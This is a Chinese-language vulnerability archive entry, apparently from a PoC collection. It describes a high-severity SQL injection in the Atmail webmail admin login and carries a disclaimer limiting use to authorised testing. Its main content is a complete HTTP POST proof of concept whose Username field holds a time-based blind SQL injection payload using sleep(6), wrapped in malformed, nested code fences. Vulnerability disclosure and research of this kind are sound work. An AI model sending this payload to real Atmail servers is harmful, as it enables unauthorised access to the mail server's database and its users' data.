---
title: Atmail存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: atmail
product: Atmail
published: '2024-08-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7877.html
biupoc_url: https://poc.biu.life/ti/bZolQJ9entM1ubHsjnFqwUVblKe4Nm-XYtF0zpKB5wq2R6iDfONAGsQuwazyZ6Kljrq-yuOS
references: []
---

# Atmail存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bZolQJ9entM1ubHsjnFqwUVblKe4Nm-XYtF0zpKB5wq2R6iDfONAGsQuwazyZ6Kljrq-yuOS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：Atmail
- **收录日期**：2024-08-09
- **PoC 状态**：Public

## 描述

AtMail是一个开源的WebMail客户端。它提供“清爽”的AjaxWebmail界面，支持通信录管理，并且支持IMAP。Atmail存在SQL注入漏洞，攻击者可以通过该漏洞获取服务器信息。

## PoC

```http
# Atmail存在SQL注入漏洞







## poc



```java

POST /index.php/admin/index/login HTTP/1.1

Content-Type: application/x-www-form-urlencoded

X-Requested-With: XMLHttpRequest

Referer: https://ip:port/

Content-Length: 153

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

Accept-Encoding: gzip,deflate,br

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36

Host: ip:port

Connection: Keep-alive



Language=ca&Password=1&Username=admin'XOR(if(now()=sysdate()%2Csleep(6)%2C0))XOR'Z&login=1&send=1&server=https://ip:port/

```
```

独立文件：[`pocs/2024/2024_atmail存在sql注入漏洞.http`](../../pocs/2024/2024_atmail存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7877.html
- 无
